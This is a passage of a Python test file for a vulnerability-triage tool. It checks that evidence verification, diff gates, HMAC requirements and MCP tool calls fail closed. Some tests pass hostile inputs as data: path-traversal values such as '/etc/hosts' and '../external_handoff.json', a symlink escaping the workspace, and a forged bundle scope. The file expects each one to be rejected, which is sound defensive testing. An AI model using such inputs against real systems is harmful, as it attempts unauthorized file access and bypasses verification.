    susp_manifest = pack_triage_evidence(plan=plan, artifacts_source=susp_arts, output_dir=susp_dir)
    with VppDatabase(db_path, read_only=False) as rw_db:
        update_triage_run_evidence(
            rw_db, run_id="run-bod-01", triage_id=triage_id, manifest=susp_manifest, status="PACKED"
        )
    rc_gate = run_triage_command(
        get_args(
            [
                "triage",
                "verify",
                "--portable",
                str(susp_dir),
                "--fail-on",
                "suspicious",
                "--db",
                str(db_path),
            ]
        )
    )
    assert rc_gate == 2
    with VppDatabase(db_path, read_only=True) as ro_db:
        tr_susp = get_triage_run(ro_db, triage_id=triage_id, run_id="run-bod-01")
        assert tr_susp is not None and tr_susp["status"] == "PACKED"
        ver_cnt = ro_db.execute(
            "SELECT COUNT(*) FROM ledger_events WHERE run_id = ? AND event_type = 'TRIAGE_EVIDENCE_VERIFIED'",
            ["run-bod-01"],
        ).fetchone()[0]
        assert ver_cnt == 0


def test_r5_aud_02_diff_triage_unverified_catches_waived_and_escalated_3day_findings(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)

    # (a) Waived / mitigated 3-day target finding without clean triage MUST exit 2 in BOTH profiles
    for prof in ("default", "bod-26-04"):
        db_p = tmp_path / f"ws_aud02_{prof}.vpp.db"
        _seed_bod_workspace_db(db_p, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
        _seed_bod_workspace_db(db_p, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")
        with VppDatabase(db_p, read_only=False) as rw_db:
            rw_db.execute("UPDATE runs SET profile = ?", [prof])
            rw_db.execute(
                "UPDATE triage_decisions SET profile = ?, decision_status = 'mitigated' "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'",
                [prof],
            )
            rep = DiffEngine(rw_db).compare("r-base", "r-target")
            assert "f-3day-linux-01" in rep.unverified_3day_finding_ids
            assert evaluate_fail_gate(rep, "triage-unverified") == 2

        rc = run_diff_command(
            get_args(["diff", "--portable", "r-base", "r-target", "--db", str(db_p), "--fail-on", "triage-unverified"])
        )
        assert rc == 2

    # (b) Handoff finding escalating from 14-day in base to 3-day in target MUST trigger UNVERIFIED_MISSING & exit 2
    db_esc = tmp_path / "ws_aud02_esc.vpp.db"
    _seed_bod_workspace_db(db_esc, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_esc, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")
    with VppDatabase(db_esc, read_only=False) as rw_db:
        # Downgrade base finding to 14-day while target finding is 3-day + Forensic Triage
        rw_db.execute(
            "UPDATE triage_decisions SET sla_bucket = '14-day', sla_days = 14 "
            "WHERE run_id = 'r-base' AND finding_id = 'f-3day-linux-01'"
        )
        logger = LoggerWrapper(log_file=str(tmp_path / "aud02_esc.log"))
        pfh = PermFileHandler(
            logger,
            root_dir=tmp_path,
            allowed_roots=[tmp_path],
            enforce_roots_on_read=False,
            enforce_roots_on_write=False,
        )
        ctx = RunContext(
            paths=AppPaths.resolve(portable=True),
            pfh=pfh,
            logger=logger,
            services=Services(db=rw_db, run_id="r-base"),
            db=rw_db,
            run_id="r-base",
        )
        RemediationPass().run(ctx)
        handoff = build_remediation_handoff(rw_db, run_id="r-base", top_n=1)
        save_remediation_handoff(rw_db, handoff)
        hid = handoff["handoff_id"]

        rep_esc = DiffEngine(rw_db).compare("r-base", "r-target", verify_handoffs=[hid])
        assert rep_esc.handoff_verifications[0].forensic_triage_status == "UNVERIFIED_MISSING"
        assert "f-3day-linux-01" in rep_esc.handoff_verifications[0].unverified_3day_finding_ids
        assert evaluate_fail_gate(rep_esc, "triage-unverified") == 2


def test_r5_aud_03_mcp_create_triage_plan_rejects_handoff_file_paths(tmp_path: Path) -> None:
    ws_dir = tmp_path / "mcp_aud03"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws.vpp.db")
    ext_handoff = tmp_path / "external_handoff.json"
    ext_handoff.write_text(
        json.dumps(
            {
                "schema_version": "RemediationHandoff@1.0",
                "handoff_id": "hof_v1_0123456789abcdef",
                "run_id": "run-bod-01",
                "verification_contract": {
                    "expected_closed_finding_ids": ["f-3day-linux-01"],
                    "touched_asset_ids": ["ast-edge-linux-01"],
                },
            }
        ),
        encoding="utf-8",
    )

    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir))
    for bad_hid in (str(ext_handoff), "/etc/hosts", "../external_handoff.json", "hof_v1_nothex!"):
        res = disp.call_tool("vpp_create_triage_plan", {"run_id": "run-bod-01", "handoff_id": bad_hid})
        assert res["isError"] is True, f"Expected rejection for handoff_id={bad_hid!r}"
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-bod-01") == []


def test_r5_aud_06_mcp_symlink_prevalidation_sentinel_rollback_and_caps(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import vulnparse_pin.mcp.tools as mcp_tools_mod

    ws_dir = tmp_path / "mcp_aud06"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws.vpp.db")
    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir))

    # (a) Resource caps aligned with script_compiler (max_artifact_mb <= 4096, max_bundle_mb <= 16384)
    res_bad_art = disp.call_tool("vpp_create_triage_plan", {"run_id": "run-bod-01", "max_artifact_mb": 4097})
    assert res_bad_art["isError"] is True
    res_bad_bun = disp.call_tool("vpp_create_triage_plan", {"run_id": "run-bod-01", "max_bundle_mb": 16385})
    assert res_bad_bun["isError"] is True

    # (b) Symlinked scripts/ subdir rejected in prevalidation before touching DB
    outside_dir = tmp_path / "outside_target"
    outside_dir.mkdir()
    sym_out = ws_dir / "kit_with_symlink"
    sym_out.mkdir()
    os.symlink(str(outside_dir), str(sym_out / "scripts"))
    res_sym = disp.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-bod-01", "output_dir": str(sym_out)},
    )
    assert res_sym["isError"] is True
    assert list(outside_dir.iterdir()) == []
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-bod-01") == []

    # (c) Sentinel preexisting triage_plan.json restored byte-for-byte on mid-write failure
    rb_out = ws_dir / "kit_sentinel_rb"
    rb_out.mkdir()
    sentinel_bytes = b'{"sentinel": "MUST_SURVIVE_ROLLBACK"}\n'
    (rb_out / "triage_plan.json").write_bytes(sentinel_bytes)
    unrelated_bytes = b"keep unrelated operator notes\n"
    (rb_out / "notes.txt").write_bytes(unrelated_bytes)

    def _partial_fail_write_kit(_plan: Any, out_dir: Path, **_kw: Any) -> Dict[str, str]:
        (out_dir / "triage_plan.json").write_bytes(b'{"overwritten": true}\n')
        (out_dir / "PLAYBOOK.md").write_text("partial file", encoding="utf-8")
        raise RuntimeError("simulated mid-write crash")

    monkeypatch.setattr(mcp_tools_mod, "write_triage_plan_kit", _partial_fail_write_kit)
    res_rb = disp.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-bod-01", "output_dir": str(rb_out)},
    )
    assert res_rb["isError"] is True
    assert (rb_out / "triage_plan.json").read_bytes() == sentinel_bytes
    assert (rb_out / "notes.txt").read_bytes() == unrelated_bytes
    assert not (rb_out / "PLAYBOOK.md").exists()
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-bod-01") == []


def test_r5_aud_07_verify_large_manifest_and_require_hmac_on_verify_and_defer(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_aud07.vpp.db")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-bod-01")

    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "aud07_arts", mode="clean")
    unsigned_dir = tmp_path / "aud07_unsigned"
    pack_triage_evidence(plan=plan, artifacts_source=clean_arts, output_dir=unsigned_dir)

    # (a) --require-hmac fails closed on unsigned bundle in BOTH `vpp verify` and `vpp defer`
    assert run_verify_command(get_args(["verify", "--portable", str(unsigned_dir), "--require-hmac"])) == 1
    assert "[FAIL] TriageEvidenceManifest verification failed:" in capsys.readouterr().err

    with pytest.raises(VppError) as defer_hmac_exc:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Require HMAC test",
                    "--owner",
                    "secops",
                    "--decisions",
                    str(tmp_path / "aud07_no_write.yaml"),
                    "--triage-manifest",
                    str(unsigned_dir),
                    "--require-hmac",
                ]
            )
        )
    assert defer_hmac_exc.value.exit_code == 2
    assert not (tmp_path / "aud07_no_write.yaml").exists()

    # (b) Signed bundle passes --require-hmac with explicit --triage-hmac-env on both `verify` and `defer`
    monkeypatch.setenv("AUD07_MAC_ENV", "aud07-strong-signing-material")
    signed_dir = tmp_path / "aud07_signed"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_arts,
        output_dir=signed_dir,
        hmac_key=b"aud07-strong-signing-material",
    )
    assert (
        run_verify_command(
            get_args(
                [
                    "verify",
                    "--portable",
                    str(signed_dir),
                    "--triage-hmac-env",
                    "AUD07_MAC_ENV",
                    "--require-hmac",
                ]
            )
        )
        == 0
    )
    assert "[OK] TriageEvidenceManifest verified:" in capsys.readouterr().out

    assert (
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--asset-id",
                    "ast-edge-linux-01",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Signed HMAC verified",
                    "--owner",
                    "secops",
                    "--decisions",
                    str(tmp_path / "aud07_signed_dec.yaml"),
                    "--triage-manifest",
                    str(signed_dir),
                    "--triage-hmac-env",
                    "AUD07_MAC_ENV",
                    "--require-hmac",
                ]
            )
        )
        == 0
    )
    assert (tmp_path / "aud07_signed_dec.yaml").is_file()

    # (c) > 8 MiB (< 32 MiB) TriageEvidenceManifest@1.0 JSON file auto-delegates cleanly to triage verifier!
    manifest_file = unsigned_dir / "triage_evidence_manifest.json"
    orig_text = manifest_file.read_text(encoding="utf-8")
    # Pad with legal JSON trailing whitespace so file exceeds 8 MiB while keeping canonical JSON body identical
    padded_bytes = (orig_text + (" " * (9 * 1024 * 1024)) + "\n").encode("utf-8")
    assert len(padded_bytes) > 8 * 1024 * 1024
    manifest_file.write_bytes(padded_bytes)

    assert run_verify_command(get_args(["verify", "--portable", str(manifest_file)])) == 0
    out_text = capsys.readouterr().out
    assert "[OK] TriageEvidenceManifest verified:" in out_text



def test_r5_aud_pass2_planned_scope_sub_reenrich_pfh_and_17mib_rollback(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Pass-2 adversarial gates: R5-AUD-01 (PLANNED scope sub & --re-enrich), R5-AUD-03 (_run_triage_plan pfh), R5-AUD-06 (17 MiB pre-write refusal)."""
    from vulnparse_pin.cli.subcommands.diff_assumptions import _re_evaluate_stored_triage_assumptions

    # --- 1. R5-AUD-01 Bypass A: PLANNED row scope substitution refused by both repositories & vpp triage verify --db ---
    db_path = tmp_path / "aud_pass2.vpp.db"
    _seed_bod_workspace_db(db_path, run_id="run-p2", include_second_asset=True)
    with VppDatabase(db_path, read_only=False) as db:
        plan_3day = build_triage_plan(db, run_id="run-p2", ml_mode="off")
        save_triage_run(db, run_id="run-p2", plan=plan_3day)

    # Craft a clean bundle targeting ONLY a different asset/finding while reusing the 3-day PLANNED (run_id, triage_id)
    forged_plan = dict(plan_3day)
    forged_plan["targets"] = [plan_3day["targets"][0]]
    forged_plan["scope"] = {
        "asset_ids": ["ast-benign-99"],
        "finding_ids": ["f-benign-99"],
        "cves": ["CVE-2024-3094"],
    }
    forged_plan["target_asset_ids"] = ["ast-benign-99"]
    forged_plan["target_finding_ids"] = ["f-benign-99"]
    forged_target = dict(plan_3day["targets"][0])
    forged_target["asset_id"] = "ast-benign-99"
    forged_target["finding_ids"] = ["f-benign-99"]
    forged_plan["targets"] = [forged_target]

    benign_art = tmp_path / "benign_art"
    _write_collected_artifacts_for_plan(forged_plan, benign_art, mode="clean")
    forged_bundle = tmp_path / "forged_scope_bundle"
    forged_res = pack_triage_evidence(plan=forged_plan, artifacts_source=benign_art, output_dir=forged_bundle)
    assert forged_res["analysis"]["verdict"] == VERDICT_CLEAN

    # Direct repository update_triage_run_evidence MUST fail closed on scope mismatch
    with VppDatabase(db_path, read_only=False) as db:
        with pytest.raises(ValueError, match="scope"):
            update_triage_run_evidence(
                db,
                run_id="run-p2",
                triage_id=plan_3day["triage_id"],
                manifest=forged_res,
                status="VERIFIED",
            )
        row_still_planned = get_triage_run(db, triage_id=plan_3day["triage_id"], run_id="run-p2")
        assert row_still_planned is not None and row_still_planned["status"] == "PLANNED"

    # CLI vpp triage verify --db MUST also fail closed with VppError(exit_code=1) before mutating DB
    with pytest.raises(VppError) as exc_scope:
        run_triage_command(
            get_args(["triage", "verify", "--portable", str(forged_bundle), "--db", str(db_path)])
        )
    assert exc_scope.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as db:
        row_after_cli = get_triage_run(db, triage_id=plan_3day["triage_id"], run_id="run-p2")
        assert row_after_cli is not None and row_after_cli["status"] == "PLANNED" and row_after_cli["verdict"] is None

    # --- 2. R5-AUD-01 Bypass B: diff --re-enrich MUST preserve forensic_triage_* invalidation ---
    with VppDatabase(db_path, read_only=False) as db:
        assumed_invalid = json.dumps(
            {
                "decision_id": "dec-reenrich-3day",
                "assumed_state": {"in_kev": True, "max_cvss": 10.0},
                "expires_at": _future_iso_date(90),
                "violated_predicates": ["forensic_triage_missing"],
                "reasons": ["BOD-26-04: 3-day tier waiver requires verified CLEAN_NO_IOC_DETECTED forensic_evidence"],
            }
        )
        db.execute(
            """
            UPDATE triage_decisions
            SET decision_status = 'deferred_invalidated',
                decision_id = 'dec-reenrich-3day',
                assumed_state_json = ?
            WHERE run_id = 'run-p2' AND finding_id = 'f-3day-linux-01'
            """,
            [assumed_invalid],
        )
        _re_evaluate_stored_triage_assumptions(db, "run-p2", "run-p2")
        post_re = db.execute(
            "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'run-p2' AND finding_id = 'f-3day-linux-01'"
        ).fetchone()
        assert post_re is not None
        assert post_re[0] == "deferred_invalidated"
        post_payload = json.loads(str(post_re[1]))
        assert "forensic_triage_missing" in post_payload.get("violated_predicates", [])

    # --- 3. R5-AUD-03: _run_triage_plan forwards pfh and allow_handoff_file_fallback=False ---
    captured_kwargs: Dict[str, Any] = {}
    orig_build = build_triage_plan

    def _spy_build_plan(*p_args: Any, **p_kwargs: Any) -> Dict[str, Any]:
        captured_kwargs.update(p_kwargs)
        return orig_build(*p_args, **p_kwargs)

    import vulnparse_pin.cli.commands as cli_cmds_mod

    kit_pfh_out = tmp_path / "kit_pfh_fwd"
    with monkeypatch.context() as mp:
        mp.setattr(cli_cmds_mod, "build_triage_plan", _spy_build_plan)
        rc_plan = run_triage_command(
            get_args(
                [
                    "triage",
                    "plan",
                    "--portable",
                    "--db",
                    str(db_path),
                    "--run-id",
                    "run-p2",
                    "--output-dir",
                    str(kit_pfh_out),
                    "--ml-mode",
                    "off",
                    "--no-record",
                ]
            )
        )
        assert rc_plan == 0
    assert captured_kwargs.get("pfh") is not None
    assert captured_kwargs.get("allow_handoff_file_fallback") is False

    # --- 4. R5-AUD-06: 17 MiB pre-existing SHA256SUMS refuses fail-closed BEFORE mutating out_dir ---
    big_out = tmp_path / "mcp_17mib_out"
    big_out.mkdir(parents=True, exist_ok=True)
    big_sums = big_out / "SHA256SUMS"
    sentinel_header = b"# 17MiB SENTINEL\n"
    big_sums.write_bytes(sentinel_header + (b"A" * (17 * 1024 * 1024)))
    orig_size = big_sums.stat().st_size

    cfg_big = McpServerConfig(
        db_path=db_path,
        allow_write=True,
        mcp_scopes=frozenset({"read", "triage"}),
        workspace_root=tmp_path,
    )
    disp_big = McpToolDispatcher(cfg_big)
    res_big = disp_big.call_tool(
        "vpp_create_triage_plan",
        {"run_id": "run-p2", "output_dir": str(big_out), "ml_mode": "off"},
    )
    assert res_big["isError"] is True
    assert big_sums.stat().st_size == orig_size
    assert big_sums.read_bytes()[: len(sentinel_header)] == sentinel_header
    assert not (big_out / "triage_plan.json").exists()


@pytest.mark.asyncio
async def test_tui_3day_bod_26_04_deferral_without_verified_triage_fails_closed(
    tmp_path: Path,
) -> None:
    """TUI deferral of a BOD 26-04 3-day KEV without verified triage_runs MUST stay deferred_invalidated."""
    from textual.widgets import Input
    from vulnparse_pin.ui.app import DeferralModal, VppApp

    db_path = tmp_path / "tui_3day_fail_closed.vpp.db"
    decisions_path = tmp_path / "decisions.yaml"
    export_dir = tmp_path / "tui_exports"
    export_dir.mkdir(parents=True, exist_ok=True)
    decisions_path.write_text("version: v2\ndecisions: []\n", encoding="utf-8")

    _seed_bod_workspace_db(db_path, run_id="run-tui-fail-closed")
    app = VppApp(
        db_path=db_path,
        run_id="run-tui-fail-closed",
        decisions_path=decisions_path,
        output_dir=export_dir,
        page_size=25,
    )
    async with app.run_test(size=(130, 42)) as pilot:
        await pilot.pause()
        await pilot.press("/")
        await pilot.press("3", "0", "9", "4", "enter")
        await pilot.pause()
        target_fid = app.selected_finding_id
        assert target_fid == "f-3day-linux-01"

        await pilot.press("f")
        await pilot.pause()
        assert isinstance(app.screen, DeferralModal)
        modal = app.screen
        modal.query_one("#defer-rationale", Input).value = "Attempting unverified 3-day waiver"
        modal.query_one("#defer-owner", Input).value = "secops@example.invalid"
        await pilot.click("#defer-save")
        await pilot.pause()
        assert not isinstance(app.screen, DeferralModal)

    with VppDatabase(db_path, read_only=True) as db:
        row = db.execute(
            """
            SELECT decision_status, assumed_state_json, rationale_summary
            FROM triage_decisions
            WHERE run_id = 'run-tui-fail-closed' AND finding_id = ?
            """,
            [target_fid],
        ).fetchone()
    assert row is not None
    assert row[0] == "deferred_invalidated"
    assert "forensic_triage_missing" in (str(row[1] or "") + " " + str(row[2] or ""))


# ---------------------------------------------------------------------------
# 10. Phase 4 Final-Verifier Regression Gates (FV-01, FV-03, FV-04b, FV-04c)
# ---------------------------------------------------------------------------


def test_fv01_diff_re_enrich_clones_triage_runs_cli_and_mcp(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """FV-01: vpp diff --re-enrich (CLI & MCP) clones triage_runs cleanly for Scenario A & Scenario B."""
    from vulnparse_pin.core.assets_context import upsert_decision

    monkeypatch.chdir(tmp_path)
    future_exp = _future_iso_date(90)

    # --- Scenario A: r-target has VERIFIED CLEAN_NO_IOC_DETECTED + valid 3-day deferral ---
    db_a = tmp_path / "fv01_scenario_a.vpp.db"
    _seed_bod_workspace_db(db_a, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_a, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")

    with VppDatabase(db_a, read_only=True) as ro_db:
        plan_tgt = build_triage_plan(ro_db, run_id="r-target", ml_mode="off")
    arts_a = _write_collected_artifacts_for_plan(plan_tgt, tmp_path / "fv01_a_arts", mode="clean")
    ev_a = tmp_path / "fv01_a_ev"
    manifest_a = pack_triage_evidence(plan=plan_tgt, artifacts_source=arts_a, output_dir=ev_a)
    tid_a = manifest_a["triage_id"]
    sha_a = manifest_a["integrity"]["payload_sha256"]

    fe_a = {
        "triage_id": tid_a,
        "manifest_sha256": sha_a,
        "verdict": VERDICT_CLEAN,
    }
    dec_yaml_a = tmp_path / "fv01_a_decisions.yaml"
    upsert_decision(
        dec_yaml_a,
        {
            "id": "dec-fv01-a-3day",
            "asset_id": "ast-edge-linux-01",
            "cve_or_rule_id": "CVE-2024-3094",
            "status": "deferred",
            "rationale": "Verified clean triage backing 3-day deferral.",
            "owner": "secops@acme.test",
            "expires_at": future_exp,
            "assumptions": {"in_kev": True, "internet_facing": True},
            "forensic_evidence": fe_a,
        },
    )

    with VppDatabase(db_a, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="r-target", plan=plan_tgt, bundle_path=str(ev_a))
        update_triage_run_evidence(
            rw_db, run_id="r-target", triage_id=tid_a, manifest=manifest_a, status="VERIFIED"
        )
        stored_valid_assumed = json.dumps(
            {
                "decision_id": "dec-fv01-a-3day",
                "assumed_state": {"in_kev": True, "internet_facing": True},
                "expires_at": future_exp,
                "violated_predicates": [],
                "reasons": [],
                "forensic_evidence": fe_a,
            }
        )
        rw_db.execute(
            """
            UPDATE triage_decisions
            SET decision_status = 'deferred_valid',
                decision_id = 'dec-fv01-a-3day',
                assumed_state_json = ?
            WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'
            """,
            [stored_valid_assumed],
        )

    # CLI --re-enrich (stored assumptions, no --decisions) MUST stay exit 0 (no false invalidation)
    rc_cli_a_stored = run_diff_command(
        get_args(
            [
                "diff",
                "--portable",
                "r-base",
                "r-target",
                "--db",
                str(db_a),
                "--re-enrich",
                "--fail-on",
                "triage-unverified",
            ]
        )
    )
    assert rc_cli_a_stored == 0

    # CLI --re-enrich WITH --decisions MUST also stay exit 0
    rc_cli_a_dec = run_diff_command(
        get_args(
            [
                "diff",
                "--portable",
                "r-base",
                "r-target",
                "--db",
                str(db_a),
                "--decisions",
                str(dec_yaml_a),
                "--re-enrich",
                "--fail-on",
                "triage-unverified",
            ]
        )
    )
    assert rc_cli_a_dec == 0

    # MCP vpp_diff_and_drift(re_enrich=True) preserves valid waiver & reports gate_triggered=False
    disp_a = McpToolDispatcher(McpServerConfig(db_path=db_a, allow_write=False, workspace_root=tmp_path))
    mcp_a = disp_a.call_tool(
        "vpp_diff_and_drift",
        {
            "base_run_id": "r-base",
            "target_run_id": "r-target",
            "re_enrich": True,
            "fail_on": "triage-unverified",
        },
    )
    assert mcp_a["isError"] is False
    sc_a = mcp_a["structuredContent"]
    assert sc_a["gate_triggered"] is False
    assert sc_a["gate_exit_code"] == 0
    assert sc_a["unverified_3day_finding_ids"] == []
    assert sc_a["invalidated_assumptions"] == []

    # --- Scenario B: r-base had CLEAN, r-target has SUSPICIOUS_ESCALATE_IR -> MUST fail closed (exit 2) ---
    db_b = tmp_path / "fv01_scenario_b.vpp.db"
    _seed_bod_workspace_db(db_b, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_b, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")

    with VppDatabase(db_b, read_only=True) as ro_db:
        plan_b_base = build_triage_plan(ro_db, run_id="r-base", ml_mode="off")
        plan_b_tgt = build_triage_plan(ro_db, run_id="r-target", ml_mode="off")

    arts_b_clean = _write_collected_artifacts_for_plan(plan_b_base, tmp_path / "fv01_b_clean_arts", mode="clean")
    ev_b_clean = tmp_path / "fv01_b_clean_ev"
    manifest_b_clean = pack_triage_evidence(plan=plan_b_base, artifacts_source=arts_b_clean, output_dir=ev_b_clean)

    arts_b_susp = _write_collected_artifacts_for_plan(plan_b_tgt, tmp_path / "fv01_b_susp_arts", mode="suspicious")
    ev_b_susp = tmp_path / "fv01_b_susp_ev"
    manifest_b_susp = pack_triage_evidence(plan=plan_b_tgt, artifacts_source=arts_b_susp, output_dir=ev_b_susp)

    with VppDatabase(db_b, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="r-base", plan=plan_b_base, bundle_path=str(ev_b_clean))
        update_triage_run_evidence(
            rw_db,
            run_id="r-base",
            triage_id=plan_b_base["triage_id"],
            manifest=manifest_b_clean,
            status="VERIFIED",
        )
        save_triage_run(rw_db, run_id="r-target", plan=plan_b_tgt, bundle_path=str(ev_b_susp))
        update_triage_run_evidence(
            rw_db,
            run_id="r-target",
            triage_id=plan_b_tgt["triage_id"],
            manifest=manifest_b_susp,
            status="PACKED",
        )

    rc_cli_b = run_diff_command(
        get_args(
            [
                "diff",
                "--portable",
                "r-base",
                "r-target",
                "--db",
                str(db_b),
                "--re-enrich",
                "--fail-on",
                "triage-unverified",
            ]
        )
    )
    assert rc_cli_b == 2

    disp_b = McpToolDispatcher(McpServerConfig(db_path=db_b, allow_write=False, workspace_root=tmp_path))
    mcp_b = disp_b.call_tool(
        "vpp_diff_and_drift",
        {
            "base_run_id": "r-base",
            "target_run_id": "r-target",
            "re_enrich": True,
            "fail_on": "triage-unverified",
        },
    )
    assert mcp_b["isError"] is False
    sc_b = mcp_b["structuredContent"]
    assert sc_b["gate_triggered"] is True
    assert sc_b["gate_exit_code"] == 2
    assert "f-3day-linux-01" in sc_b["unverified_3day_finding_ids"]


def test_fv03_status_planned_and_suspicious_precedence_across_triage_diff_and_tui(
    tmp_path: Path,
) -> None:
    """FV-03: save_triage_run immutability, PLANNED rejection, and SUSPICIOUS precedence across TriagePass, diff_assumptions, and TUI."""
    from vulnparse_pin.cli.subcommands.diff_assumptions import _re_evaluate_stored_triage_assumptions
    from vulnparse_pin.ui.app import VppApp

    db_path = _seed_bod_workspace_db(tmp_path / "fv03.vpp.db", run_id="run-fv03")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-fv03", ml_mode="off")
    arts = _write_collected_artifacts_for_plan(plan, tmp_path / "fv03_arts", mode="clean")
    ev_dir = tmp_path / "fv03_ev"
    manifest = pack_triage_evidence(plan=plan, artifacts_source=arts, output_dir=ev_dir)
    tid = manifest["triage_id"]
    sha = manifest["integrity"]["payload_sha256"]
    future_exp = _future_iso_date(90)

    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-fv03", plan=plan, bundle_path=str(ev_dir))
        update_triage_run_evidence(
            rw_db, run_id="run-fv03", triage_id=tid, manifest=manifest, status="VERIFIED"
        )
        # (a) save_triage_run MUST refuse overwriting/downgrading an already PACKED/VERIFIED row
        with pytest.raises(ValueError, match="already-packed/verified"):
            save_triage_run(rw_db, run_id="run-fv03", plan=plan)

    waiver_entry = {
        "id": "dec-fv03-3day",
        "asset_id": "ast-edge-linux-01",
        "cve_or_rule_id": "CVE-2024-3094",
        "status": "deferred",
        "rationale": "FV-03 test waiver.",
        "owner": "secops@acme.test",
        "expires_at": future_exp,
        "assumptions": {"in_kev": True, "internet_facing": True},
        "forensic_evidence": {
            "triage_id": tid,
            "manifest_sha256": sha,
            "verdict": VERDICT_CLEAN,
        },
    }
    logger = LoggerWrapper(log_file=str(tmp_path / "fv03.log"))
    pfh = PermFileHandler(
        logger,
        root_dir=tmp_path,
        allowed_roots=[tmp_path],
        enforce_roots_on_read=False,
        enforce_roots_on_write=False,
    )

    def _run_triage() -> Tuple[str, Dict[str, Any]]:
        reg = DecisionsRegistry([waiver_entry])
        with VppDatabase(db_path, read_only=False) as db:
            ctx = RunContext(
                paths=AppPaths.resolve(portable=True),
                pfh=pfh,
                logger=logger,
                services=Services(db=db, run_id="run-fv03", decisions_registry=reg),
                db=db,
                run_id="run-fv03",
                decisions_registry=reg,
            )
            TriageDecisionPass(profile="bod-26-04", decisions_registry=reg).run(ctx)
            row = db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'run-fv03' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert row is not None
            return str(row[0]), json.loads(str(row[1]))

    # Baseline clean VERIFIED row is valid in TriageDecisionPass AND auto-attached in TUI
    st_ok, sj_ok = _run_triage()
    assert st_ok == "deferred_valid" and sj_ok["violated_predicates"] == []
    app = VppApp(db_path=db_path, run_id="run-fv03", output_dir=tmp_path)
    with VppDatabase(db_path, read_only=True) as ro_db:
        tui_fe_ok = app._lookup_verified_forensic_evidence_for_finding(
            ro_db,
            {"asset_id": "ast-edge-linux-01", "finding_id": "f-3day-linux-01"},
        )
    assert tui_fe_ok is not None and tui_fe_ok["triage_id"] == tid

    # (b) Force DB status='PLANNED' (simulating legacy/corrupted row) -> MUST fail closed in TriagePass AND diff_assumptions
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET status = 'PLANNED' WHERE run_id = 'run-fv03' AND triage_id = ?",
            [tid],
        )
    st_pl, sj_pl = _run_triage()
    assert st_pl == "deferred_invalidated"
    assert "forensic_triage_not_clean" in sj_pl["violated_predicates"]

    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            UPDATE triage_decisions
            SET decision_status = 'deferred_valid',
                assumed_state_json = ?
            WHERE run_id = 'run-fv03' AND finding_id = 'f-3day-linux-01'
            """,
            [
                json.dumps(
                    {
                        "decision_id": "dec-fv03-3day",
                        "assumed_state": {"in_kev": True, "internet_facing": True},
                        "expires_at": future_exp,
                        "violated_predicates": [],
                        "reasons": [],
                        "forensic_evidence": waiver_entry["forensic_evidence"],
                    }
                )
            ],
        )
        _re_evaluate_stored_triage_assumptions(rw_db, "run-fv03", "run-fv03")
        da_pl = rw_db.execute(
            "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'run-fv03' AND finding_id = 'f-3day-linux-01'"
        ).fetchone()
        assert da_pl is not None and da_pl[0] == "deferred_invalidated"
        assert "forensic_triage_not_clean" in json.loads(str(da_pl[1]))["violated_predicates"]

    # (c) Restore clean row to VERIFIED, then insert a newer SUSPICIOUS_ESCALATE_IR row covering the same finding
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET status = 'VERIFIED', updated_at_utc = '2026-06-01T00:05:00Z' WHERE run_id = 'run-fv03' AND triage_id = ?",
            [tid],
        )
        rw_db.execute(
            """
